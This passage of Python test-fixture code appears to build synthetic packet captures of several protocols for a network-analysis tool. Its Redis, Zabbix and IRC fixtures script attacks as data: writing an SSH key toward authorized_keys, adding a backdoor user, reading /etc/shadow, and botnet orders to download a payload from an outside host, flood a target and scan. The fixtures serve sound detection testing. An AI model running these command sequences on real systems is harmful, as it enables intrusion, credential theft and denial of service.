            _udp_packet(RIP_ROUTER, RIP_SCANNER, 520, 40520,
                        _rip(2, 1, [(2, '10.0.0.0', '0.0.0.0', '0.0.0.0', 1, 0), (2, '172.16.0.0', '0.0.0.0', '0.0.0.0', 2, 0)])),
            _udp6_packet(RIPNG_ROUTER, RIPNG_GROUP, 521, 521, ripng)]


def write_rip_pcap(path):
    write_pcap(path, rip_packets())


# ---------------------------------------------------------------- Tunnels

# Two sites (TUNNEL_SITE_A, TUNNEL_SITE_B) joined by GRE, a TCP connection
# between their LANs crossing it both ways; a VXLAN overlay between two
# hosts; a Teredo client reaching its relay; a scanner's IP-in-IP probe
# whose inner packet goes back to the scanner; and a 6in4 packet.
TUNNEL_SITE_A, TUNNEL_SITE_B = '192.0.2.10', '192.0.2.20'
VXLAN_A, VXLAN_B, TEREDO_CLIENT, TEREDO_RELAY = '10.1.0.70', '10.1.0.71', '10.1.0.72', '198.51.100.30'
TUNNEL_SCANNER, TUNNEL_TARGET, SIXIN4_SENDER = '198.51.100.19', '10.1.0.1', '198.51.100.20'


def _ipv4_wrap(src, dst, proto, payload):
    s, d = socket.inet_aton(src), socket.inet_aton(dst)
    ip = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(payload), 1, 0, 64, proto, 0, s, d)
    ip = ip[:10] + struct.pack('!H', _checksum(ip)) + ip[12:]
    return b'\x00' * 6 + b'\x11' * 6 + struct.pack('!H', 0x0800) + ip + payload


def _teredo_bubble():
    """A Teredo bubble: an IPv6 header with no next header (59) and nothing after it."""
    s, d = socket.inet_pton(socket.AF_INET6, '2001:0:c633:641e::1'), socket.inet_pton(socket.AF_INET6, '2001:db8::1')
    return struct.pack('!IHBB', 6 << 28, 0, 59, 64) + s + d


def tunnel_packets():
    inner = lambda packet: packet[14:]          # an Ethernet frame's IP packet
    gre = lambda packet: _ipv4_wrap(*packet[0], 47, b'\x00\x00\x08\x00' + inner(packet[1]))
    syn = _tcp_packet('10.10.0.5', '10.20.0.7', 51000, 443, 1, 0, 0x02)
    syn_ack = _tcp_packet('10.20.0.7', '10.10.0.5', 443, 51000, 1, 2, 0x12)
    ack = _tcp_packet('10.10.0.5', '10.20.0.7', 51000, 443, 2, 2, 0x10)
    vxlan_frame = _udp_packet('172.16.5.1', '172.16.5.2', 40000, 53, b'\x00\x01\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00')
    teredo = _udp6_packet('2001:0:c633:641e::1', '2001:db8::1', 40001, 7, b'ping')
    return [gre(((TUNNEL_SITE_A, TUNNEL_SITE_B), syn)), gre(((TUNNEL_SITE_B, TUNNEL_SITE_A), syn_ack)),
            gre(((TUNNEL_SITE_A, TUNNEL_SITE_B), ack)),
            _udp_packet(VXLAN_A, VXLAN_B, 50000, 4789, b'\x08\x00\x00\x00\x00\x13\x88\x00' + vxlan_frame),
            _udp_packet(TEREDO_CLIENT, TEREDO_RELAY, 50444, 3544, inner(teredo)),
            _udp_packet(TEREDO_CLIENT, TEREDO_RELAY, 50444, 3544, _teredo_bubble()),
            _ipv4_wrap(TUNNEL_SCANNER, TUNNEL_TARGET, 4,
                       inner(_udp_packet(TUNNEL_TARGET, TUNNEL_SCANNER, 33000, 33001, b'probe'))),
            _ipv4_wrap(SIXIN4_SENDER, TUNNEL_TARGET, 41, inner(_udp6_packet('2002:c633:6414::1', '2001:db8::2',
                                                                            40002, 7, b'6in4')))]


def write_tunnel_pcap(path):
    write_pcap(path, tunnel_packets())


# An ICMP port unreachable about each of a VXLAN, a Teredo and a GRE packet,
# quoting the whole of it as Linux does (up to 576 bytes) - the tunnel and
# the packet inside both. Each is about the outer packet: Suricata counts
# the first two on the tunnel's outer flow, and GRE's (no outer flow) on
# none (tests/data/icmp_tunnel_fixture.eve.json, Suricata 8.0.7).

def _icmp_unreachable_quoting(src, dst, about, quote=548):
    inner = about[14:14 + quote]
    icmp = struct.pack('!BBHI', 3, 3, 0, 0) + inner
    icmp = icmp[:2] + struct.pack('!H', _checksum(icmp)) + icmp[4:]
    s, d = socket.inet_aton(src), socket.inet_aton(dst)
    ip = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(icmp), 1, 0, 64, 1, 0, s, d)
    ip = ip[:10] + struct.pack('!H', _checksum(ip)) + ip[12:]
    return b'\x00' * 6 + b'\x11' * 6 + struct.pack('!H', 0x0800) + ip + icmp


def icmp_tunnel_packets():
    vxlan_frame = _udp_packet('172.16.5.1', '172.16.5.2', 40000, 53, b'\x00\x01\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00')
    vxlan = _udp_packet(VXLAN_A, VXLAN_B, 50000, 4789, b'\x08\x00\x00\x00\x00\x13\x88\x00' + vxlan_frame)
    teredo = _udp_packet(TEREDO_CLIENT, TEREDO_RELAY, 50444, 3544,
                         _udp6_packet('2001:0:c633:641e::1', '2001:db8::1', 40001, 7, b'ping')[14:])
    syn = _tcp_packet('10.10.0.5', '10.20.0.7', 51000, 443, 1, 0, 0x02)
    gre = _ipv4_wrap(TUNNEL_SITE_A, TUNNEL_SITE_B, 47, b'\x00\x00\x08\x00' + syn[14:])
    return [vxlan, _icmp_unreachable_quoting(VXLAN_B, VXLAN_A, vxlan),
            teredo, _icmp_unreachable_quoting(TEREDO_RELAY, TEREDO_CLIENT, teredo),
            gre, _icmp_unreachable_quoting(TUNNEL_SITE_B, TUNNEL_SITE_A, gre)]


def write_icmp_tunnel_pcap(path):
    write_pcap(path, icmp_tunnel_packets())


# ---------------------------------------------------------------- XDMCP

# A client (XDMCP_CLIENT) asking a login manager (XDMCP_SERVER, port
# 177), which is willing, then requesting a session - the X authorization
# cookie in the Accept must never be kept; a scanner (XDMCP_SCANNER) nobody
# answered; a broadcast query answered by one server willing and one not;
# and a request declined.
XDMCP_CLIENT, XDMCP_SERVER, XDMCP_BUSY, XDMCP_SCANNER = '10.1.0.40', '10.1.0.62', '10.1.0.63', '198.51.100.21'
XDMCP_PROBER, XDMCP_BROADCAST = '198.51.100.22', '10.1.0.255'
XDMCP_COOKIE = bytes(range(0xa0, 0xb0))


def _array8(value):
    value = value.encode() if isinstance(value, str) else value
    return struct.pack('!H', len(value)) + value


def _arrays8(values):
    return bytes([len(values)]) + b''.join(_array8(v) for v in values)


def _xdmcp(opcode, body):
    return struct.pack('!HHH', 1, opcode, len(body)) + body


def xdmcp_packets():
    query = lambda names=(): _xdmcp(2, _arrays8(names))
    willing = lambda host, status: _xdmcp(5, _array8('') + _array8(host) + _array8(status))
    request = lambda auth: _xdmcp(7, struct.pack('!H', 0) + b'\x01' + struct.pack('!H', 0) +
                                  _arrays8([socket.inet_aton(XDMCP_CLIENT)]) + _array8(auth) + _array8('') +
                                  _arrays8(['MIT-MAGIC-COOKIE-1']) + _array8('Linux 1'))
    accept = _xdmcp(8, struct.pack('!I', 0x1234) + _array8('') + _array8('') + _array8('MIT-MAGIC-COOKIE-1') +
                    _array8(XDMCP_COOKIE))
    manage = _xdmcp(10, struct.pack('!IH', 0x1234, 0) + _array8('MIT-unspecified'))
    decline = _xdmcp(9, _array8('Authentication failed') + _array8('XDM-AUTHENTICATION-1') + _array8(''))

    def ask(src, sport, dst, message):
        return _udp_packet(src, dst, sport, 177, message)

    def answer(src, dst, dport, message):
        return _udp_packet(src, dst, 177, dport, message)
    return [ask(XDMCP_CLIENT, 40177, XDMCP_SERVER, query()),
            answer(XDMCP_SERVER, XDMCP_CLIENT, 40177, willing('labsrv', 'Linux 5.15.0-91-generic, load: 0.08')),
            ask(XDMCP_CLIENT, 40177, XDMCP_SERVER, request('')),
            answer(XDMCP_SERVER, XDMCP_CLIENT, 40177, accept),
            ask(XDMCP_CLIENT, 40177, XDMCP_SERVER, manage),
            ask(XDMCP_SCANNER, 41000, XDMCP_SERVER, query()),
            ask(XDMCP_CLIENT, 40178, XDMCP_BROADCAST, _xdmcp(1, _arrays8([]))),
            answer(XDMCP_SERVER, XDMCP_CLIENT, 40178, willing('labsrv', 'Linux 5.15.0-91-generic, load: 0.08')),
            answer(XDMCP_BUSY, XDMCP_CLIENT, 40178, _xdmcp(6, _array8('busybox') + _array8('Too many sessions'))),
            ask(XDMCP_PROBER, 41001, XDMCP_SERVER, query(['XDM-AUTHENTICATION-1'])),
            answer(XDMCP_SERVER, XDMCP_PROBER, 41001, willing('labsrv', 'Willing to manage')),
            ask(XDMCP_PROBER, 41001, XDMCP_SERVER, request('XDM-AUTHENTICATION-1')),
            answer(XDMCP_SERVER, XDMCP_PROBER, 41001, decline)]


def write_xdmcp_pcap(path):
    write_pcap(path, xdmcp_packets())


# ---------------------------------------------------------------- TLS failures
#
# TLS 1.2 over TCP, where the handshake's alerts are readable: a client
# refusing the server's self-signed certificate (DTLS_CERTIFICATE, not
# valid until 2026 - the capture is from 2023) with Unknown CA, a server
# turning a client away with Handshake Failure, and a completed handshake
# whose closing alert is encrypted - which no one can read, so it's no
# record.

TLS_FAILURE_CLIENT = '10.1.0.10'
TLS_REFUSED_SERVER, TLS_UNWILLING_SERVER, TLS_GOOD_SERVER = '10.1.0.44', '10.1.0.45', '10.1.0.46'
TLS_REFUSED_SNI = 'vpn.example'


def _tls12_record(content_type, payload):
    return struct.pack('!BHH', content_type, 0x0303, len(payload)) + payload


def _tls12_handshake(msg_type, body):
    return bytes([msg_type]) + struct.pack('!I', len(body))[1:] + body


def _tls12_client_hello(sni):
    name = sni.encode()
    exts = (_ext(0x0000, struct.pack('!HBH', len(name) + 3, 0, len(name)) + name)
            + _ext(0x000a, struct.pack('!HH', 2, 0x0017)) + _ext(0x000b, b'\x01\x00')
            + _ext(0x000d, struct.pack('!HH', 2, 0x0403)))
    suites = struct.pack('!HH', 0xc02b, 0xc02f)
    body = (struct.pack('!H', 0x0303) + bytes(range(32)) + b'\x00' + struct.pack('!H', len(suites)) + suites
            + b'\x01\x00' + struct.pack('!H', len(exts)) + exts)
    return _tls12_record(22, _tls12_handshake(1, body))


def _tls12_server_flight():
    hello = _tls12_handshake(2, struct.pack('!H', 0x0303) + bytes(range(64, 96)) + b'\x00'
                             + struct.pack('!HB', 0xc02b, 0) + struct.pack('!H', 0))
    cert = len(DTLS_CERTIFICATE).to_bytes(3, 'big') + DTLS_CERTIFICATE
    certificate = _tls12_handshake(11, len(cert).to_bytes(3, 'big') + cert)
    return _tls12_record(22, hello + certificate + _tls12_handshake(14, b''))


def _tls12_alert(description):
    return _tls12_record(21, bytes([2, description]))       # fatal


def tls_failure_packets():
    refused = tcp_segments(TLS_FAILURE_CLIENT, TLS_REFUSED_SERVER, 41201, 443, [
        (True, _tls12_client_hello(TLS_REFUSED_SNI)), (False, _tls12_server_flight()),
        (True, _tls12_alert(48))])                                                    # unknown_ca
    unwilling = tcp_segments(TLS_FAILURE_CLIENT, TLS_UNWILLING_SERVER, 41202, 443, [
        (True, _tls12_client_hello('legacy.example')), (False, _tls12_alert(40))])   # handshake_failure
    ccs, finished = _tls12_record(20, b'\x01'), _tls12_record(22, bytes(40))       # Finished: encrypted
    completed = tcp_segments(TLS_FAILURE_CLIENT, TLS_GOOD_SERVER, 41203, 443, [
        (True, _tls12_client_hello('good.example')), (False, _tls12_server_flight()),
        (True, _tls12_record(22, _tls12_handshake(16, b'\x41' + bytes(65))) + ccs + finished),
        (False, ccs + finished), (True, _tls12_record(23, bytes(48))),
        (True, _tls12_record(21, bytes(26)))])                                       # an encrypted alert
    return refused + unwilling + completed


def write_tls_failure_pcap(path):
    write_pcap(path, tls_failure_packets())


# ---------------------------------------------------------------- Redis
#
# Shaped on a capture of Redis 8.0.2 and redis-cli. REDIS_SERVER asks for
# a password: CLIENT:43000 sends PING without one (NOAUTH), CLIENT:43001
# sends inline commands, as netcat does - a wrong password (WRONGPASS),
# then INFO (NOAUTH). CLIENT:43002 logs in (S3cretPass) and reads INFO
# (split across two segments), sets and gets a key, tries to point the
# save at /root/.ssh/authorized_keys (refused: protected config), stores
# an SSH key and saves, makes the server a replica of 10.66.66.66:21000
# and back, tries to load a module (refused), runs Lua, adds a user
# (its password Backd00r!), turns appendonly off and flushes everything.
# CLIENT:43003 speaks RESP3 to REDIS_OPEN, which asks for no password:
# HELLO 3, KEYS *, two SETs pipelined in one segment, then SUBSCRIBE and
# a message pushed to it.

REDIS_SERVER = '198.51.100.101'
REDIS_OPEN = '198.51.100.102'
REDIS_INFO = (b'# Server\r\nredis_version:8.0.2\r\nredis_mode:standalone\r\nos:Linux 6.12.113+deb13-amd64 x86_64\r\n'
              b'tcp_port:6379\r\n\r\n# Replication\r\nrole:master\r\nconnected_slaves:0\r\n')


def _resp(*args):
    out = b'*%d\r\n' % len(args)
    for arg in args:
        arg = arg.encode() if isinstance(arg, str) else arg
        out += b'$%d\r\n%s\r\n' % (len(arg), arg)
    return out


def _resp_bulk(data):
    return b'$%d\r\n%s\r\n' % (len(data), data)


def redis_packets():
    ok = b'+OK\r\n'
    noauth = b'-NOAUTH Authentication required.\r\n'
    protected = b"-ERR CONFIG SET failed (possibly related to argument '%s') - can't set protected config\r\n"
    info = _resp_bulk(REDIS_INFO)
    session = [(True, _resp('AUTH', 'S3cretPass')), (False, ok),
               (True, _resp('INFO', 'server')), (False, info[:40]), (False, info[40:])]
    for command, reply in ((('SET', 'session:1', 'hello'), ok), (('GET', 'session:1'), _resp_bulk(b'hello')),
                           (('CONFIG', 'SET', 'dir', '/root/.ssh'), protected % b'dir'),
                           (('CONFIG', 'SET', 'dbfilename', 'authorized_keys'), protected % b'dbfilename'),
                           (('SET', 'crackit', '\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 attacker@kali\n\n'), ok),
                           (('SAVE',), ok), (('REPLICAOF', '10.66.66.66', '21000'), ok), (('REPLICAOF', 'NO', 'ONE'), ok),
                           (('MODULE', 'LOAD', '/tmp/exp.so'), b'-ERR MODULE command not allowed.\r\n'),
                           (('EVAL', "return redis.call('dbsize')", '0'), b':2\r\n'),
                           (('ACL', 'SETUSER', 'backdoor', 'on', '>Backd00r!', '~*', '+@all'), ok),
                           (('CONFIG', 'SET', 'appendonly', 'no'), ok), (('FLUSHALL',), ok)):
        session += [(True, _resp(*command)), (False, reply)]
    hello = (b'%7\r\n+server\r\n+redis\r\n+version\r\n+7.2.4\r\n+proto\r\n:3\r\n+id\r\n:5\r\n+mode\r\n+standalone\r\n'
             b'+role\r\n+master\r\n+modules\r\n*0\r\n')
    open_session = [(True, _resp('HELLO', '3')), (False, hello),
                    (True, _resp('KEYS', '*')), (False, b'*2\r\n$6\r\nuser:1\r\n$6\r\nuser:2\r\n'),
                    (True, _resp('SET', 'a', '1') + _resp('SET', 'b', '2')), (False, b'+OK\r\n+OK\r\n'),
                    (True, _resp('SUBSCRIBE', 'news')), (False, b'>3\r\n$9\r\nsubscribe\r\n$4\r\nnews\r\n:1\r\n'),
                    (False, b'>3\r\n$7\r\nmessage\r\n$4\r\nnews\r\n$5\r\nhello\r\n')]
    return (tcp_segments(CLIENT, REDIS_SERVER, 43000, 6379, [(True, _resp('PING')), (False, noauth)])
            + tcp_segments(CLIENT, REDIS_SERVER, 43001, 6379, [
                (True, b'AUTH wrongpass\r\nINFO\r\n'),
                (False, b'-WRONGPASS invalid username-password pair or user is disabled.\r\n' + noauth)])
            + tcp_segments(CLIENT, REDIS_SERVER, 43002, 6379, session)
            + tcp_segments(CLIENT, REDIS_OPEN, 43003, 6379, open_session))


def write_redis_pcap(path):
    write_pcap(path, redis_packets())


# ---------------------------------------------------------------- Zabbix
#
# Shaped on a capture of Zabbix agent 7.0.22. CLIENT runs zabbix_get
# against ZABBIX_AGENT (port 10050): agent.version, system.run[id] (run:
# uid=0(root)...), system.run[cat /etc/passwd] (refused - Unsupported
# item key) and a 7.0 JSON passive check of system.uname. ZABBIX_AGENT
# asks ZABBIX_SERVER (10051) for its active checks twice - given
# system.uptime, system.run[cat /etc/passwd | head -3] and
# vfs.file.contents[/etc/shadow], and the first time a remote command
# (id 1001: id; uname -a) - and sends its data: the passwd lines and the
# command's output. ZABBIX_PROXY fetches its configuration, which carries
# a host's IPMI password and TLS PSK and a secret macro. CLIENT asks the
# server to run script 6 on host 10596, which fails.

ZABBIX_SERVER = '198.51.100.103'
ZABBIX_AGENT = '198.51.100.104'
ZABBIX_PROXY = '198.51.100.105'


def _zabbix(data):
    data = data if isinstance(data, bytes) else json.dumps(data, separators=(',', ':')).encode()
    return b'ZBXD\x01' + struct.pack('<II', len(data), 0) + data


def zabbix_packets():
    passive = [('agent.version', b'7.0.22'), ('system.run[id]', b'uid=0(root) gid=0(root) groups=0(root)'),
               ('system.run[cat /etc/passwd]', b'ZBX_NOTSUPPORTED\x00Unsupported item key.')]
    packets = []
    port = 43100
    for key, value in passive:
        packets += tcp_segments(CLIENT, ZABBIX_AGENT, port, 10050, [(True, _zabbix(key.encode())), (False, _zabbix(value))])
        port += 1
    packets += tcp_segments(CLIENT, ZABBIX_AGENT, port, 10050, [
        (True, _zabbix({'request': 'passive checks', 'data': [{'key': 'system.uname', 'timeout': 3}]})),
        (False, _zabbix({'version': '7.0.22', 'variant': 1, 'data': [{'value': 'Linux web01 6.12.113 x86_64'}]}))])
    items = [{'key': 'system.uptime', 'itemid': 1, 'delay': '5s', 'lastlogsize': 0, 'mtime': 0},
             {'key': 'system.run[cat /etc/passwd | head -3]', 'itemid': 2, 'delay': '5s', 'lastlogsize': 0, 'mtime': 0},
             {'key': 'vfs.file.contents[/etc/shadow]', 'itemid': 3, 'delay': '5s', 'lastlogsize': 0, 'mtime': 0}]
    ask = {'request': 'active checks', 'host': 'web01', 'config_revision': 0, 'session': 'a1b2', 'version': '7.0.22',
           'variant': 1}
    passwd = 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin'
    exchanges = [
        (ask, {'response': 'success', 'config_revision': 3, 'data': items,
               'commands': [{'command': 'id; uname -a', 'id': 1001, 'wait': 1}]}),
        ({'request': 'agent data', 'session': 'a1b2', 'version': '7.0.22', 'variant': 1, 'host': 'web01',
          'data': [{'itemid': 1, 'value': '1218215', 'id': 1, 'clock': 1794046455, 'ns': 1},
                   {'itemid': 2, 'value': passwd, 'id': 2, 'clock': 1794046455, 'ns': 2}],
          'commands': [{'id': 1001, 'value': 'uid=0(root) gid=0(root) groups=0(root)\nLinux web01 6.12.113'}]},
         {'response': 'success', 'info': 'processed: 2; failed: 0; total: 2; seconds spent: 0.000100'}),
        (dict(ask, config_revision=3), {'response': 'success', 'config_revision': 3, 'data': items}),
        ({'request': 'agent data', 'session': 'a1b2', 'version': '7.0.22', 'variant': 1, 'host': 'web01',
          'data': [{'itemid': 3, 'value': 'root:*:20753:0:99999:7:::', 'id': 3, 'clock': 1794046456, 'ns': 3}]},
         {'response': 'success', 'info': 'processed: 1; failed: 0; total: 1; seconds spent: 0.000100'})]
    port = 43200
    for request, response in exchanges:
        packets += tcp_segments(ZABBIX_AGENT, ZABBIX_SERVER, port, 10051, [(True, _zabbix(request)), (False, _zabbix(response))])
        port += 1
    config = {'data': {
        'hosts': {'fields': ['hostid', 'host', 'status', 'ipmi_username', 'ipmi_password', 'tls_psk_identity', 'tls_psk'],
                  'data': [[10620, 'db01', 0, 'admin', 'ipmiPass1', 'psk01', '1f87b6e3a0c2d4'],
                           [10621, 'web01', 0, '', '', '', '']]},
        'globalmacro': {'fields': ['globalmacroid', 'macro', 'value', 'type'],
                        'data': [[2, '{$SNMP_COMMUNITY}', 'public', 0], [3, '{$DB.PASSWORD}', 'Sup3rS3cret', 1]]}},
        'config_revision': 8}
    packets += tcp_segments(ZABBIX_PROXY, ZABBIX_SERVER, 43300, 10051, [
        (True, _zabbix({'request': 'proxy config', 'host': 'Proxy1', 'version': '7.0.17', 'session': 'c3d4',
                        'config_revision': 0})), (False, _zabbix(config))])
    packets += tcp_segments(CLIENT, ZABBIX_SERVER, 43301, 10051, [
        (True, _zabbix({'request': 'command', 'scriptid': '6', 'sid': '3e9d', 'clientip': CLIENT, 'hostid': '10596'})),
        (False, _zabbix({'response': 'failed', 'info': 'Zabbix agent interface is not defined for host [Testhost]'}))])
    return packets


def write_zabbix_pcap(path):
    write_pcap(path, zabbix_packets())


# ---------------------------------------------------------------- IRC
#
# Shaped on a capture of ngIRCd 27. IRC_SERVER (6667) asks for a server
# password: CLIENT:43400 gives the wrong one and is closed. IRC_HERDER:43401
# registers as herder, joins #ddos, keys it (s3cr3tkey), sets its topic to
# a download order, orders a SYN flood and a scan, asks the bot's VERSION
# and fails an OPER. CLIENT:43402, the bot, finds herder taken (433), takes
# USA|83621, is refused a wrong key (475), joins with the right one - the
# topic, the herder's orders and its own flood report - answers VERSION as
# mIRC, offers loot.zip by DCC, identifies to NickServ (botpass) and quits.
# CLIENT:43403 is another bot on IRC_ALT_SERVER's port 6669, whose welcome
# arrives split across two segments: [DEU|W10]48213, told .update by a
# private message.

IRC_SERVER = '198.51.100.106'
IRC_HERDER = '198.51.100.107'
IRC_ALT_SERVER = '198.51.100.108'


def _irc(*lines):
    return b''.join(line.encode() + b'\r\n' for line in lines)


def irc_packets():
    host = 'irc.evilnet.example'
    welcome = lambda nick: _irc(f':{host} 001 {nick} :Welcome to the Internet Relay Network {nick}',
                                f':{host} 004 {nick} {host} ngircd-27 abBcCFiIoqrRswx abehiIklmMnoOPqQrRstvVz',
                                f':{host} 005 {nick} RFC2812 IRCD=ngIRCd NETWORK=EvilNet CHANTYPES=#&+ :are supported')
    bot = 'USA|83621'
    topic = '!download http://198.51.100.66/bins/x86 /tmp/.x'
    failed = [(True, _irc('PASS wrongpw', 'NICK lurker', 'USER lurker 0 * :Lurker')),
              (False, _irc('ERROR :Closing connection: lurker[~lurker@10.1.0.10] (Access denied: Bad password?)'))]
    herder = [(True, _irc('PASS ircPass1', 'NICK herder', 'USER herder 0 * :Bot Herder')), (False, welcome('herder')),
              (True, _irc('JOIN #ddos')), (False, _irc(':herder!~herder@198.51.100.107 JOIN :#ddos')),
              (True, _irc('MODE #ddos +k s3cr3tkey', f'TOPIC #ddos :{topic}')),
              (False, _irc(f':herder!~herder@198.51.100.107 TOPIC #ddos :{topic}')),
              (True, _irc('PRIVMSG #ddos :!ddos.syn 203.0.113.50 80 120')),
              (False, _irc(f':{bot}!~x00x@10.1.0.10 PRIVMSG #ddos :[DDoS]: Flooding 203.0.113.50:80 for 120 seconds.')),
              (True, _irc(f'PRIVMSG {bot} :\x01VERSION\x01')),
              (False, _irc(f':{bot}!~x00x@10.1.0.10 NOTICE herder :\x01VERSION mIRC v6.17 Khaled Mardam-Bey\x01')),
              (True, _irc('PRIVMSG #ddos :.scan 445 10.0.0.0/8')),
              (False, _irc(f':{bot}!~x00x@10.1.0.10 PRIVMSG herder :\x01DCC SEND loot.zip 3325256770 5050 48213\x01')),
              (True, _irc('OPER admin wrongoper')), (False, _irc(f':{host} 464 herder :Invalid password')),
              (True, _irc('QUIT :done'))]
    bot_side = [(True, _irc('PASS ircPass1', 'NICK herder')), (False, _irc(f':{host} 433 * herder :Nickname already in use')),
                (True, _irc(f'NICK {bot}', 'USER x00x 0 * :x')), (False, welcome(bot)),
                (True, _irc('JOIN #ddos wrongkey')),
                (False, _irc(f':{host} 475 {bot} #ddos :Cannot join channel (+k) -- Wrong channel key')),
                (True, _irc('JOIN #ddos s3cr3tkey')),
                (False, _irc(f':{bot}!~x00x@10.1.0.10 JOIN :#ddos', f':{host} 332 {bot} #ddos :{topic}',
                             f':{host} 353 {bot} = #ddos :{bot} @herder')),
                (False, _irc(':herder!~herder@198.51.100.107 PRIVMSG #ddos :!ddos.syn 203.0.113.50 80 120')),
                (True, _irc('PRIVMSG #ddos :[DDoS]: Flooding 203.0.113.50:80 for 120 seconds.')),
                (False, _irc(f':herder!~herder@198.51.100.107 PRIVMSG {bot} :\x01VERSION\x01')),
                (True, _irc('NOTICE herder :\x01VERSION mIRC v6.17 Khaled Mardam-Bey\x01')),
                (False, _irc(':herder!~herder@198.51.100.107 PRIVMSG #ddos :.scan 445 10.0.0.0/8')),
                (True, _irc('PRIVMSG herder :\x01DCC SEND loot.zip 3325256770 5050 48213\x01')),
                (True, _irc('PRIVMSG NickServ :IDENTIFY botpass')), (True, _irc('QUIT :bye')),
                (False, _irc(f'ERROR :Closing connection: {bot}[~x00x@10.1.0.10] ("bye")'))]
    other = '[DEU|W10]48213'
    alt_welcome = welcome(other).replace(host.encode(), b'irc.alt.example')
    alt = [(True, _irc(f'NICK {other}', 'USER w10 0 * :w10')), (False, alt_welcome[:30]), (False, alt_welcome[30:]),
           (False, _irc(f':boss!~boss@203.0.113.9 PRIVMSG {other} :.update http://203.0.113.9/w.exe'))]
    return (tcp_segments(CLIENT, IRC_SERVER, 43400, 6667, failed) + tcp_segments(IRC_HERDER, IRC_SERVER, 43401, 6667, herder)
            + tcp_segments(CLIENT, IRC_SERVER, 43402, 6667, bot_side)
            + tcp_segments(CLIENT, IRC_ALT_SERVER, 43403, 6669, alt))


def write_irc_pcap(path):
    write_pcap(path, irc_packets())
